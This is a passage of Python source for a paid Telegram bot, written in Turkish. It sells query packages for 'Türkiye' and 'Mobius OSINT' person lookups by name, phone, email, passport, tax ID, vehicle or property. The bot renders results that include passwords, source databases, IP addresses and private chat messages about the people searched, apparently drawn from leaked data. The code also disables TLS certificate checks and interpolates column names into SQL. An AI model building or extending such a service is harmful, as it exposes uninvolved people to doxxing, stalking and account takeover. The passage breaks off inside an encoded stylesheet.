def turkey_set(user_id, col, val):
    try:
        turkey_init_user(user_id)
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute(f"UPDATE turkey_users SET {col}=? WHERE user_id=?", (val, user_id))
        conn.commit(); conn.close()
    except Exception:
        pass

def turkey_get_balance(user_id):
    return int(turkey_get(user_id, "query_balance") or 0)

def turkey_add_balance(user_id, amount):
    turkey_set(user_id, "query_balance", turkey_get_balance(user_id) + int(amount))

def turkey_has_premium(user_id):
    """Süre paketi aktif mi?"""
    if user_id == ADMIN_ID:
        return True
    until = (turkey_get(user_id, "premium_until") or "").strip()
    if not until:
        return False
    try:
        dt = datetime.strptime(until[:19], "%Y-%m-%d %H:%M:%S")
        return dt > datetime.now()
    except Exception:
        try:
            dt = datetime.strptime(until[:10], "%Y-%m-%d")
            return dt >= datetime.now().replace(hour=0, minute=0, second=0, microsecond=0)
        except Exception:
            return False

def turkey_premium_left_text(user_id):
    until = (turkey_get(user_id, "premium_until") or "").strip()
    if not until:
        return ""
    try:
        dt = datetime.strptime(until[:19], "%Y-%m-%d %H:%M:%S")
        left = dt - datetime.now()
        if left.total_seconds() <= 0:
            return ""
        days = left.days
        hours = left.seconds // 3600
        if days > 0:
            return f"{days}g {hours}s"
        mins = (left.seconds % 3600) // 60
        return f"{hours}s {mins}dk"
    except Exception:
        return until[:16]

def turkey_set_premium_days(user_id, days):
    """Süre paketini uzat (üstüne ekle)."""
    turkey_init_user(user_id)
    base = datetime.now()
    until = (turkey_get(user_id, "premium_until") or "").strip()
    if until:
        try:
            cur = datetime.strptime(until[:19], "%Y-%m-%d %H:%M:%S")
            if cur > base:
                base = cur
        except Exception:
            pass
    new_until = (base + __import__("datetime").timedelta(days=int(days))).strftime("%Y-%m-%d %H:%M:%S")
    turkey_set(user_id, "premium_until", new_until)
    return new_until

def turkey_get_free_left(user_id):
    """Tek seferlik free hak — yenilenmez."""
    if user_id == ADMIN_ID or turkey_has_premium(user_id):
        return 999999
    free_used = int(turkey_get(user_id, "free_used") or 0)
    return max(0, TURKEY_FREE_LIMIT - free_used)

def turkey_can_query(user_id):
    if user_id == ADMIN_ID:
        return True
    if turkey_has_premium(user_id):
        return True
    if turkey_get_free_left(user_id) > 0:
        return True
    return turkey_get_balance(user_id) > 0

def turkey_use_query(user_id):
    """1 sorgu düş. Admin / süre paketi: düşmez. Önce free (toplam 10), sonra bakiye. Free yenilenmez."""
    if user_id == ADMIN_ID:
        return True
    if turkey_has_premium(user_id):
        try:
            total = int(turkey_get(user_id, "total_queries") or 0)
            turkey_set(user_id, "total_queries", total + 1)
        except Exception:
            pass
        return True
    free_used = int(turkey_get(user_id, "free_used") or 0)
    if free_used < TURKEY_FREE_LIMIT:
        turkey_set(user_id, "free_used", free_used + 1)
    else:
        bal = turkey_get_balance(user_id)
        if bal <= 0:
            return False
        turkey_set(user_id, "query_balance", bal - 1)
    try:
        total = int(turkey_get(user_id, "total_queries") or 0)
        turkey_set(user_id, "total_queries", total + 1)
    except Exception:
        pass
    return True

def turkey_status_text(user_id):
    """Canlı sayaç metni."""
    if user_id == ADMIN_ID:
        return "👑 Admin — <b>Sınırsız</b>"
    if turkey_has_premium(user_id):
        left = turkey_premium_left_text(user_id)
        return f"⭐ Süre paketi aktif — kalan: <b>{left}</b> (sınırsız sorgu)"
    free_left = turkey_get_free_left(user_id)
    bal = turkey_get_balance(user_id)
    return (
        f"🆓 Ücretsiz hak: <b>{free_left}/{TURKEY_FREE_LIMIT}</b> | "
        f"💰 Bakiye: <b>{bal}</b>"
    )

def turkey_packages_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_sep("HAK PAKETLERİ"))
    mk.add(_btn(f"20 hak — 45", "turkey_buy_q_20", "primary", icon="star"))
    mk.add(_btn(f"45 hak — 68", "turkey_buy_q_45", "success", icon="star"))
    mk.add(_btn(f"65 hak — 89", "turkey_buy_q_65", "primary", icon="star"))
    mk.add(_btn(f"85 hak — 120", "turkey_buy_q_85", "success", icon="star"))
    mk.add(_btn(f"100 hak — 200", "turkey_buy_q_100", "danger", icon="star"))
    mk.add(_sep("SÜRE PAKETLERİ (sınırsız)"))
    mk.add(_btn(f"3 Günlük — 100", "turkey_buy_t_3", "primary", icon="search"))
    mk.add(_btn(f"Haftalık (7g) — 300", "turkey_buy_t_7", "success", icon="search"))
    mk.add(_btn(f"Aylık (30g) — 500", "turkey_buy_t_30", "danger", icon="search"))
    mk.add(_btn("Sınırsız — @dijitaliz", "turkey_unlimited_info", "primary", icon="search"))
    mk.add(_btn("Türkiye Menü", "menu_turkey", "primary", icon="turkey"))
    return mk

def turkey_no_balance_text(user_id):
    free_left = turkey_get_free_left(user_id)
    bal = turkey_get_balance(user_id)
    return (
        "❌ <b>Türkiye sorgu hakkın kalmadı!</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"🆓 Ücretsiz hak: <b>{free_left}/{TURKEY_FREE_LIMIT}</b>\n"
        f"💰 Bakiye: <b>{bal}</b>\n\n"
        "💎 Ücretsiz hakların bitti. Devam etmek için paket satın al."
    )




# ══════════════════════════════════════════════════════════════
#  MOBIUS SEARCH OSINT
# ══════════════════════════════════════════════════════════════
_MOBIUS_LAST_TS = 0.0

def mobius_init_user(user_id):
    try:
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute("INSERT OR IGNORE INTO mobius_users (user_id) VALUES (?)", (user_id,))
        conn.commit(); conn.close()
    except Exception:
        pass

def mobius_get(user_id, col):
    try:
        mobius_init_user(user_id)
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute(f"SELECT {col} FROM mobius_users WHERE user_id=?", (user_id,))
        r = c.fetchone(); conn.close()
        return r[0] if r else 0
    except Exception:
        return 0

def mobius_set(user_id, col, val):
    try:
        mobius_init_user(user_id)
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute(f"UPDATE mobius_users SET {col}=? WHERE user_id=?", (val, user_id))
        conn.commit(); conn.close()
    except Exception:
        pass

def mobius_get_free_used(user_id):
    return int(mobius_get(user_id, "free_used") or 0)

def mobius_get_balance(user_id):
    return int(mobius_get(user_id, "query_balance") or 0)

def mobius_get_total(user_id):
    return int(mobius_get(user_id, "total_queries") or 0)

def mobius_can_query(user_id):
    if user_id == ADMIN_ID:
        return True, "admin"
    if mobius_get_free_used(user_id) < MOBIUS_FREE_LIMIT:
        return True, "free"
    if mobius_get_balance(user_id) > 0:
        return True, "balance"
    return False, None

def mobius_use_query(user_id):
    if user_id == ADMIN_ID:
        mobius_set(user_id, "total_queries", mobius_get_total(user_id) + 1)
        return True, "admin"
    free_used = mobius_get_free_used(user_id)
    if free_used < MOBIUS_FREE_LIMIT:
        mobius_set(user_id, "free_used", free_used + 1)
        mobius_set(user_id, "total_queries", mobius_get_total(user_id) + 1)
        return True, "free"
    bal = mobius_get_balance(user_id)
    if bal > 0:
        mobius_set(user_id, "query_balance", bal - 1)
        mobius_set(user_id, "total_queries", mobius_get_total(user_id) + 1)
        return True, "balance"
    return False, None

def mobius_add_balance(user_id, amount):
    mobius_set(user_id, "query_balance", mobius_get_balance(user_id) + int(amount))

def mobius_packages_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn(f"{MOBIUS_PACKAGE_15} Sorgu — {MOBIUS_PRICE_15}", "mobius_buy_15", "primary", icon="search"))
    mk.add(_btn(f"{MOBIUS_PACKAGE_75} Sorgu — {MOBIUS_PRICE_75}", "mobius_buy_75", "success", icon="search"))
    mk.add(_btn(f"{MOBIUS_PACKAGE_300} Sorgu — {MOBIUS_PRICE_300}", "mobius_buy_300", "primary", icon="search"))
    mk.add(_btn(f"{MOBIUS_PACKAGE_1000} Sorgu — {MOBIUS_PRICE_1000}", "mobius_buy_1000", "danger", icon="search"))
    mk.add(_btn("Geri", "tool_mobius", "danger", icon="back"))
    return mk

def mobius_kb(user_id):
    mk = InlineKeyboardMarkup(row_width=1)
    free_left = max(0, MOBIUS_FREE_LIMIT - mobius_get_free_used(user_id))
    bal = mobius_get_balance(user_id)
    if user_id == ADMIN_ID:
        durum = "👑 Admin — Sınırsız"
    else:
        durum = f"🆓 Free: {free_left}/{MOBIUS_FREE_LIMIT}  |  💰 Bakiye: {bal}"
    mk.add(_btn(f"{durum}", "noop", icon="search"))
    mk.add(_btn("Sorgu Yap", "mobius_search", "primary", icon="search"))
    mk.add(_btn("Paket Satin Al", "mobius_packages", "success", icon="gift"))
    mk.add(_btn("İstatistiklerim", "mobius_stats", "primary", icon="stats"))
    mk.add(_btn("Geri", "goto_tools", "danger", icon="back"))
    return mk

def mobius_no_balance_text(user_id):
    free_left = max(0, MOBIUS_FREE_LIMIT - mobius_get_free_used(user_id))
    bal = mobius_get_balance(user_id)
    return (
        "❌ <b>Telegram OSINT sorgu hakkın kalmadı!</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"🆓 Free: <b>{free_left}</b>/{MOBIUS_FREE_LIMIT}\n"
        f"💰 Bakiye: <b>{bal}</b>\n\n"
        "💎 Paketler:\n"
        f"• {MOBIUS_PACKAGE_15} → <b>{MOBIUS_PRICE_15}⭐</b>\n"
        f"• {MOBIUS_PACKAGE_75} → <b>{MOBIUS_PRICE_75}⭐</b>\n"
        f"• {MOBIUS_PACKAGE_300} → <b>{MOBIUS_PRICE_300}⭐</b>\n"
        f"• {MOBIUS_PACKAGE_1000} → <b>{MOBIUS_PRICE_1000}⭐</b>"
    )

def _mobius_rate_wait():
    global _MOBIUS_LAST_TS
    now = time.time()
    wait = MOBIUS_MIN_INTERVAL - (now - _MOBIUS_LAST_TS)
    if wait > 0:
        time.sleep(wait)
    _MOBIUS_LAST_TS = time.time()

def mobius_api_request(path, method="GET", json_body=None, retries=2):
    url = MOBIUS_BASE_URL.rstrip("/") + path
    headers = {"X-API-Key": MOBIUS_API_KEY}
    data = None
    if json_body is not None:
        headers["Content-Type"] = "application/json"
        data = json.dumps(json_body, ensure_ascii=False).encode("utf-8")
    last_err = None
    for attempt in range(retries + 1):
        try:
            _mobius_rate_wait()
            r = requests.request(method, url, headers=headers, data=data, timeout=35, verify=False)
            if r.status_code == 429 and attempt < retries:
                time.sleep(5)
                continue
            try:
                return r.status_code, r.json()
            except Exception:
                return r.status_code, {"raw": (r.text or "")[:3000]}
        except Exception as e:
            last_err = str(e)
            if attempt < retries:
                time.sleep(2)
                continue
            return 0, {"error": last_err}
    return 0, {"error": last_err or "Bilinmeyen hata"}

def mobius_search(query, search_type=None):
    body = {"query": str(query).strip()}
    if search_type:
        body["type"] = search_type
    return mobius_api_request("/api/v1/search", method="POST", json_body=body)

def mobius_type_kb():
    mk = InlineKeyboardMarkup(row_width=2)
    mk.add(
        _btn("Kisisel Bilgiler", "mobius_t_fio", "success", icon="profile"),
        _btn("Telefon", "mobius_t_phone", "primary", icon="phone"),
    )
    mk.add(
        _btn("E-posta", "mobius_t_email", "primary", icon="email"),
        _btn("Arac", "mobius_t_vehicle", "primary", icon="car"),
    )
    mk.add(
        _btn("VKontakte", "mobius_t_vk", "success", icon="search"),
        _btn("TikTok/IG/OK", "mobius_t_social", "primary", icon="music"),
    )
    mk.add(
        _btn("Telegram", "mobius_t_tg", "success", icon="telegram"),
        _btn("Pasaport", "mobius_t_passport", "primary", icon="passport"),
    )
    mk.add(
        _btn("Surucu/SNILS", "mobius_t_docs", "primary", icon="passport"),
        _btn("INN", "mobius_t_inn", "primary", icon="id"),
    )
    mk.add(
        _btn("Domain/IP", "mobius_t_net", "success", icon="domain"),
        _btn("Gayrimenkul", "mobius_t_realty", "primary", icon="building"),
    )
    mk.add(
        _btn("Tuzel kisi", "mobius_t_company", "primary", icon="building"),
        _btn("Otomatik", "mobius_t_auto", "success", icon="auto"),
    )
    mk.add(_btn("Geri", "tool_mobius", "danger", icon="back"))
    return mk


def _mq(s, n=500):
    if s is None:
        return "—"
    s = str(s).strip()
    if not s or s.lower() in ("none", "null"):
        return "—"
    s = s.replace("&amp;", "&")
    if len(s) > n:
        s = s[: n - 1] + "…"
    return html.escape(s)


_MOBIUS_KEY_EMOJI = {
    "user_id": "🆔", "telegram id": "🆔", "tg_id": "🆔", "id": "🆔",
    "username": "👤", "юзернейм": "👤", "nickname": "🏷",
    "first_name": "📛", "last_name": "📛", "name": "📛", "имя": "📛", "fullname": "📛",
    "phone": "📱", "bio": "📝", "о себе": "📝",
    "email": "📧", "password": "🔑", "database": "🗄️",
    "ip": "🌐", "country": "🌍", "gender": "⚧", "lang": "🗣",
    "link": "🔗", "regdate": "📅", "bday": "🎂",
    "facebookid": "📘", "vkid": "📘", "steamid": "🎮",
    "usernames_history": "📜", "история юзернеймов": "📜",
    "first_names_history": "📜", "история имён": "📜",
    "найдено чатов": "💬", "сообщений в чатах": "✉️",
    "первое сообщение": "🕐", "последнее сообщение": "🕐",
    "название чата": "💬", "ссылка / юзернейм": "🔗",
    "сообщений пользователя": "✉️", "чат": "💬",
    "дата и время": "📅", "текст сообщения": "💭",
    "подарок": "🎁", "отправитель": "↪️", "nft подарок": "🖼",
    "модель": "🧩", "оценка": "💰", "всего подарков": "🎁",
    "gift_received": "📥", "gift_sent": "📤",
    "gift_received_cnt": "📥", "gift_sent_cnt": "📤",
    "messages_count": "✉️", "chats_count": "💬",
    "gifts_count": "🎁", "dc_id": "🖥", "is_premium": "⭐",
    "followers": "👥", "location": "📍", "avatar": "🖼",
    "type": "📂", "status": "✅", "source": "📡", "target": "🎯",
}


def _mobius_key_label(k):
    kl = str(k).strip()
    em = _MOBIUS_KEY_EMOJI.get(kl.lower())
    if em:
        return f"{em} {html.escape(kl)}"
    return f"• {html.escape(kl)}"


def _mobius_fmt_value(v, depth=0):
    """Degeri metin satirlari olarak dondur (tum icerik)."""
    lines = []
    pad = "  " * depth
    if v is None or v == "" or v == [] or v == {}:
        return [pad + "—"]
    if isinstance(v, dict):
        for kk, vv in v.items():
            if vv is None or vv == "" or vv == [] or vv == {}:
                continue
            if isinstance(vv, (dict, list)):
                lines.append(f"{pad}{_mobius_key_label(kk)}:")
                lines.extend(_mobius_fmt_value(vv, depth + 1))
            else:
                lines.append(f"{pad}{_mobius_key_label(kk)}: <code>{_mq(vv, 400)}</code>")
        return lines or [pad + "—"]
    if isinstance(v, list):
        for i, item in enumerate(v, 1):
            if isinstance(item, dict):
                lines.append(f"{pad}<b>#{i}</b>")
                lines.extend(_mobius_fmt_value(item, depth + 1))
            else:
                lines.append(f"{pad}{i}. <code>{_mq(item, 300)}</code>")
        return lines or [pad + "—"]
    return [pad + f"<code>{_mq(v, 500)}</code>"]


def _mobius_extract_all(resp):
    """
    API cevabini kaynak bazli bolumlere ayir.
    Her bolum: (baslik, icerik_objesi) — icerik_objesi list/dict/str olabilir.
    Hicbir kayit atilmaz.
    """
    sections = []
    results = resp.get("results")
    groups = resp.get("groups")

    if isinstance(results, dict) and results:
        for source_key, sdata in results.items():
            title = source_key
            payload = sdata
            if isinstance(sdata, dict):
                title = sdata.get("source") or sdata.get("service") or source_key
                # Tercihen result altini goster; yoksa tum sdata
                if "result" in sdata:
                    inner = sdata["result"]
                    meta = []
                    if sdata.get("stype") or sdata.get("kind_tag"):
                        meta.append(("Tür", sdata.get("stype") or sdata.get("kind_tag")))
                    if sdata.get("target"):
                        meta.append(("Hedef", sdata.get("target")))
                    if isinstance(inner, dict) and inner.get("status") is not None:
                        meta.append(("HTTP", inner.get("status")))
                    payload = {"_meta": meta, "_body": inner}
                else:
                    payload = sdata
            sections.append((str(title), payload))

    if isinstance(groups, dict) and groups:
        for gname, gdata in groups.items():
            sections.append((str(gname), gdata))

    # Baska ust seviye faydali alanlar
    extra = {}
    for k in ("data", "records", "items", "raw"):
        if k in resp and resp[k]:
            extra[k] = resp[k]
    if extra:
        sections.append(("Ek veri", extra))

    return sections


def _mobius_section_lines(title, payload):
    lines = [f"┌ 📡 <b>{html.escape(str(title))}</b>"]
    if isinstance(payload, dict) and "_meta" in payload and "_body" in payload:
        for mk, mv in payload.get("_meta") or []:
            lines.append(f"│ {_mobius_key_label(mk)}: <code>{_mq(mv, 80)}</code>")
        body = payload["_body"]
        # data.results veya dogrudan list
        if isinstance(body, dict):
            data = body.get("data")
            if isinstance(data, dict) and isinstance(data.get("results"), dict):
                for sub_k, sub_v in data["results"].items():
                    lines.append(f"│")
                    lines.append(f"│ ▸ <b>{html.escape(str(sub_k))}</b>")
                    for row in _mobius_fmt_value(sub_v, 0):
                        lines.append(f"│ {row}")
            elif isinstance(data, list):
                for row in _mobius_fmt_value(data, 0):
                    lines.append(f"│ {row}")
            else:
                # tum body
                for row in _mobius_fmt_value(body, 0):
                    lines.append(f"│ {row}")
        elif isinstance(body, list):
            for row in _mobius_fmt_value(body, 0):
                lines.append(f"│ {row}")
        else:
            lines.append(f"│ <code>{_mq(body, 500)}</code>")
    else:
        for row in _mobius_fmt_value(payload, 0):
            lines.append(f"│ {row}")
    lines.append("└")
    return lines





def mobius_format_tr(resp, aranan, search_type=None):
    return mobius_build_html_report(resp, aranan, search_type)

_MOBIUS_TR = {
    "user_id": "Kullanıcı ID", "Telegram ID": "Telegram ID", "tg_id": "Telegram ID",
    "username": "Kullanıcı adı", "Username": "Kullanıcı adı", "Юзернейм": "Kullanıcı adı",
    "first_name": "Ad", "last_name": "Soyad", "name": "İsim", "Имя": "İsim", "FullName": "Tam ad",
    "phone": "Telefon", "Phone": "Telefon", "bio": "Biyografi", "О себе": "Biyografi",
    "email": "E-posta", "Email": "E-posta", "password": "Şifre", "Password": "Şifre",
    "database": "Veritabanı", "IP": "IP", "Link": "Bağlantı",
    "Название чата": "Sohbet", "Чат": "Sohbet", "Ссылка / Юзернейм": "Bağlantı",
    "Сообщений пользователя": "Mesaj sayısı", "Текст сообщения": "Mesaj", "Дата и время": "Tarih",
    "Первое сообщение": "İlk mesaj", "Последнее сообщение": "Son mesaj",
    "Первое сообщение в чате": "İlk mesaj", "Последнее сообщение в чате": "Son mesaj",
    "Найдено чатов": "Sohbet sayısı", "Сообщений в чатах": "Toplam mesaj",
    "История юзернеймов": "Kullanıcı adı geçmişi", "История имён": "İsim geçmişi",
    "usernames_history": "Kullanıcı adı geçmişi", "first_names_history": "İsim geçmişi",
    "Подарок": "Hediye", "NFT Подарок": "NFT Hediye", "Отправитель": "Gönderen",
    "Модель": "Model", "Оценка": "Değer", "Всего подарков": "Toplam hediye",
    "gift_received": "Alınan hediye", "gift_sent": "Gönderilen hediye",
    "messages_count": "Mesaj sayısı", "chats_count": "Sohbet sayısı", "gifts_count": "Hediye sayısı",
    "NickName": "Takma ad", "title": "Başlık", "text": "Mesaj", "date": "Tarih",
}

def _mobius_tr_key(k):
    if k in _MOBIUS_TR:
        return _MOBIUS_TR[k]
    kl = str(k).lower()
    for rk, rv in _MOBIUS_TR.items():
        if rk.lower() == kl:
            return rv
    return str(k)

def _mobius_css_js():
    import base64 as _b64
    css = _b64.b64decode("Cjpyb290ewpjb2xvci1zY2hlbWU6bGlnaHQ7Ci0tYmc6I2ZmZmZmZjstLWZnOiMwYTBhMGE7LS1mZy0yOiM2YjZiNmI7LS1mZy0zOiNhM2EzYTM7LS1saW5lOiNlNWU1ZTU7LS11cDojMWE3ZjM3OwotLXplYnJhOiNmNWY1ZjU7LS1ob3ZlcjojZWJlYmViOwoKLS1mb250OiJHb2xvcyBUZXh0IixzeXN0ZW0tdWksLWFwcGxlLXN5c3RlbSwiU2Vnb2UgVUkiLFJvYm90bywiSGVsdmV0aWNhIE5ldWUiLApBcmlhbCxzYW5zLXNlcmlmOwotLW1lYXN1cmU6MTEwMHB4Oy0tZ3V0dGVyOjI0cHg7LS1iYXI6NjBweDstLWluZGV4OjQ0cHg7Cn0KQG1lZGlhIChwcmVmZXJzLWNvbG9yLXNjaGVtZTpkYXJrKXs6cm9vdDpub3QoW2RhdGEtdGhlbWU9ImxpZ2h0Il0pewpjb2xvci1zY2hlbWU6ZGFyazsKLS1iZzojMGEwYTBhOy0tZmc6I2Y1ZjVmNTstLWZnLTI6IzlhOWE5YTstLWZnLTM6IzZiNmI2YjstLWxpbmU6IzJhMmEyYTstLXVwOiMzZmI5NTA7Ci0temVicmE6IzE1MTUxNTstLWhvdmVyOiMxZjFmMWY7Cn19Cjpyb290W2RhdGEtdGhlbWU9ImRhcmsiXXsKY29sb3Itc2NoZW1lOmRhcms7Ci0tYmc6IzBhMGEwYTstLWZnOiNmNWY1ZjU7LS1mZy0yOiM5YTlhOWE7LS1mZy0zOiM2YjZiNmI7LS1saW5lOiMyYTJhMmE7LS11cDojM2ZiOTUwOwotLXplYnJhOiMxNTE1MTU7LS1ob3ZlcjojMWYxZjFmOwp9CgoqLDo6YmVmb3JlLDo6YWZ0ZXJ7Ym94LXNpemluZzpib3JkZXItYm94fQpbaGlkZGVuXXtkaXNwbGF5Om5vbmUgIWltcG9ydGFudH0KaHRtbHstd2Via2l0LXRleHQtc2l6ZS1hZGp1c3Q6MTAwJTt0ZXh0LXNpemUtYWRqdXN0OjEwMCU7c2Nyb2xsLWJlaGF2aW9yOnNtb290aH0KYm9keXttYXJnaW46MDtiYWNrZ3JvdW5kOnZhcigtLWJnKTtjb2xvcjp2YXIoLS1mZyk7Zm9udC1mYW1pbHk6dmFyKC0tZm9udCk7CmZvbnQtc2l6ZToxNnB4O2xpbmUtaGVpZ2h0OjEuNTU7Zm9udC12YXJpYW50LW51bWVyaWM6dGFidWxhci1udW1zOwotd2Via2l0LWZvbnQtc21vb3RoaW5nOmFudGlhbGlhc2VkfQphe2NvbG9yOmluaGVyaXQ7dGV4dC1kZWNvcmF0aW9uOnVuZGVybGluZTt0ZXh0LWRlY29yYXRpb24tdGhpY2tuZXNzOjFweDsKdGV4dC1kZWNvcmF0aW9uLWNvbG9yOnZhcigtLWZnLTMpO3RleHQtdW5kZXJsaW5lLW9mZnNldDozcHh9CmE6aG92ZXJ7dGV4dC1kZWNvcmF0aW9uLWNvbG9yOmN1cnJlbnRDb2xvcn0KOmZvY3VzLXZpc2libGV7b3V0bGluZToycHggc29saWQgdmFyKC0tZmcpO291dGxpbmUtb2Zmc2V0OjJweH0KLndyYXB7bWF4LXdpZHRoOnZhcigtLW1lYXN1cmUpO21hcmdpbjowIGF1dG87cGFkZGluZzowIHZhcigtLWd1dHRlcil9Ci5wYWdle3BhZGRpbmctYm90dG9tOjgwcHh9Ci5jYXBze3RleHQtdHJhbnNmb3JtOnVwcGVyY2FzZTtsZXR0ZXItc3BhY2luZzouMDhlbTtjb2xvcjp2YXIoLS1mZy0yKTtmb250LXNpemU6MTJweDsKZm9udC13ZWlnaHQ6NTAwfQoubXV0ZWR7Y29sb3I6dmFyKC0tZmctMyl9CgovKiBUaGUgYmFyIGNhcnJpZXMgd2hhdCBoYXMgdG8gYmUgaW4gcmVhY2ggb24gZXZlcnkgc2NyZWVuIG9mIHRoZSBmaWxlOiB3aG9zZQogICBicmFuZCBpdCBpcywgdGhlIGZpbHRlciwgYW5kIHRoZSB0aGVtZS4gKi8KLnRvcHtwb3NpdGlvbjpzdGlja3k7dG9wOjA7ei1pbmRleDoyMDtiYWNrZ3JvdW5kOnZhcigtLWJnKTsKYm9yZGVyLWJvdHRvbToxcHggc29saWQgdmFyKC0tbGluZSl9Ci50b3AgLndyYXB7ZGlzcGxheTpmbGV4O2FsaWduLWl0ZW1zOmNlbnRlcjtnYXA6MTZweDtoZWlnaHQ6dmFyKC0tYmFyKX0KLmJyYW5ke2ZsZXg6bm9uZTtkaXNwbGF5OmZsZXg7YWxpZ24taXRlbXM6Y2VudGVyO2dhcDoxMHB4O2ZvbnQtc2l6ZToxNnB4Owpmb250LXdlaWdodDo3MDA7bGV0dGVyLXNwYWNpbmc6LjE4ZW07dGV4dC10cmFuc2Zvcm06dXBwZXJjYXNlfQouYnJhbmQgc3Zne2ZsZXg6bm9uZX0KLmZpbmR7ZmxleDoxIDEgYXV0bzttaW4td2lkdGg6MDttYXgtd2lkdGg6MzYwcHg7aGVpZ2h0OjM0cHg7bWFyZ2luLWxlZnQ6YXV0bzsKcGFkZGluZzowIDEycHg7Y29sb3I6dmFyKC0tZmcpO2JhY2tncm91bmQ6dHJhbnNwYXJlbnQ7Ym9yZGVyOjFweCBzb2xpZCB2YXIoLS1saW5lKTsKYm9yZGVyLXJhZGl1czowO2ZvbnQ6aW5oZXJpdDtmb250LXNpemU6MTRweDstd2Via2l0LWFwcGVhcmFuY2U6bm9uZTthcHBlYXJhbmNlOm5vbmV9Ci5maW5kOjpwbGFjZWhvbGRlcntjb2xvcjp2YXIoLS1mZy0zKX0KLmZpbmQ6Zm9jdXN7b3V0bGluZTpub25lO2JvcmRlci1jb2xvcjp2YXIoLS1mZyl9Ci50aGVtZXtmbGV4Om5vbmU7aGVpZ2h0OjM0cHg7cGFkZGluZzowIDE0cHg7Y29sb3I6dmFyKC0tZmctMik7YmFja2dyb3VuZDp0cmFuc3BhcmVudDsKYm9yZGVyOjFweCBzb2xpZCB2YXIoLS1saW5lKTtib3JkZXItcmFkaXVzOjA7Y3Vyc29yOnBvaW50ZXI7Zm9udDppbmhlcml0O2ZvbnQtc2l6ZToxMnB4Owpmb250LXdlaWdodDo1MDA7bGV0dGVyLXNwYWNpbmc6LjA4ZW07dGV4dC10cmFuc2Zvcm06dXBwZXJjYXNlfQoudGhlbWU6aG92ZXJ7Y29sb3I6dmFyKC0tZmcpO2JvcmRlci1jb2xvcjp2YXIoLS1mZyl9CgovKiBJZGVudGl0eSAqLwoua2lja2Vye21hcmdpbjozNnB4IDAgMjhweH0KLndob3tkaXNwbGF5OmZsZXg7YWxpZ24taXRlbXM6Y2VudGVyO2dhcDoyMHB4O2ZsZXgtd3JhcDp3cmFwfQovKiBGYWNlcyBhcmUgdGhlIG9uZSB0aGluZyB3aXRoIHJvdW5kZWQgY29ybmVycy4gIFRoZSBzaXRlJ3Mgc3F1YXJlIGVkZ2VzIHN1aXQKICAgYSBjb250cm9sOyBvbiBhIHBvcnRyYWl0IHRoZXkgcmVhZCBhcyBhIGNyb3AsIGFuZCBldmVyeSBjbGllbnQgdGhlIHJlYWRlcgogICBrbm93cyBhIGZhY2UgZnJvbSByb3VuZHMgaXQuICBBIHNoYXJlIG9mIHRoZSBzaWRlIHJhdGhlciB0aGFuIHBpeGVscywgc28gdGhlCiAgIHBob25lJ3Mgc21hbGxlciB0aWxlIGtlZXBzIHRoZSBzYW1lIHNoYXBlLiAqLwouc2lnaWx7ZmxleDpub25lO3dpZHRoOjcycHg7aGVpZ2h0OjcycHg7ZGlzcGxheTpncmlkO3BsYWNlLWl0ZW1zOmNlbnRlcjsKYmFja2dyb3VuZDp2YXIoLS1mZyk7Y29sb3I6dmFyKC0tYmcpO2ZvbnQtc2l6ZToyNnB4O2ZvbnQtd2VpZ2h0OjcwMDsKbGV0dGVyLXNwYWNpbmc6LS4wMmVtO2JvcmRlci1yYWRpdXM6MjUlO292ZXJmbG93OmhpZGRlbn0KLnNpZ2lsLnBoe29iamVjdC1maXQ6Y292ZXI7YmFja2dyb3VuZDp2YXIoLS1saW5lKX0KLyogVGhlIHNhbWUgaWRlYSBvbmUgc2l6ZSBkb3duLCBpbiBmcm9udCBvZiBldmVyeSBjaGF0IGluIGEgbGlzdDogYSBuYW1lIGlzIGEKICAgc3RyaW5nIHRvIHJlYWQsIGEgZmFjZSBpcyB0aGUgdGhpbmcgdGhlIHJlYWRlciBhbHJlYWR5IGtub3dzIGZyb20gdGhlaXIgb3duCiAgIGNsaWVudC4gIEVtcHR5IGJ5IGRlc2lnbiDigJQgdGhlIGZpbHRlciBtYXRjaGVzIGEgcm93IG9uIGl0cyB0ZXh0LCBhbmQgdGhpcwogICBtdXN0IG5vdCBwdXQgYW55IHRoZXJlLiAgRWFjaCBwaWN0dXJlIGxhbmRzIGluIGEgY2xhc3Mgb2YgaXRzIG93biBzbyBhIGNoYXQKICAgaW4gdGhyZWUgdGFibGVzIGNvc3RzIG9uZSBjb3B5IG9mIGl0LiAgQSB0aWxlIHdpdGhvdXQgYSBwaWN0dXJlIGRyYXdzIGEKICAgc2lsaG91ZXR0ZSDigJQgb25lIHBlcnNvbiwgb3IgdHdvIGZvciBhIGNoYXQg4oCUIG92ZXIgYSBjb2xvdXIgZml4ZWQgYnkgaXRzCiAgIGh1ZSwgc28gdGhlIHNhbWUgc3ViamVjdCBpcyB0aGUgc2FtZSBjb2xvdXIgaW4gZXZlcnkgdGFibGUuICBUaGUgaWNvbnMgbGl2ZQogICBoZXJlIG9uY2UsIGFzIGJhY2tncm91bmRzOiBhIHJvc3RlciBydW5zIHRvIHRlbnMgb2YgdGhvdXNhbmRzIG9mIHJvd3MuICovCi5hdntmbGV4Om5vbmU7ZGlzcGxheTppbmxpbmUtYmxvY2s7d2lkdGg6MjBweDtoZWlnaHQ6MjBweDttYXJnaW4tcmlnaHQ6OHB4Owp2ZXJ0aWNhbC1hbGlnbjotNXB4O2JvcmRlci1yYWRpdXM6MzAlO2JhY2tncm91bmQ6dmFyKC0tbGluZSkgY2VudGVyL2NvdmVyIG5vLXJlcGVhdH0KLmF2LmdlbntiYWNrZ3JvdW5kOmhzbCh2YXIoLS1oKSAzOCUgNDYlKSB1cmwoImRhdGE6aW1hZ2Uvc3ZnK3htbCwlM0NzdmcgeG1sbnM9J2h0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnJyB2aWV3Qm94PScwIDAgMjQgMjQnIGZpbGw9JyUyM2ZmZiclM0UlM0NjaXJjbGUgY3g9JzEyJyBjeT0nOS41JyByPSc0LjMnLyUzRSUzQ3BhdGggZD0nTTMuNiAyNGMwLTQuOSAzLjgtOC40IDguNC04LjRzOC40IDMuNSA4LjQgOC40eicvJTNFJTNDL3N2ZyUzRSIpIGNlbnRlci8xMDAl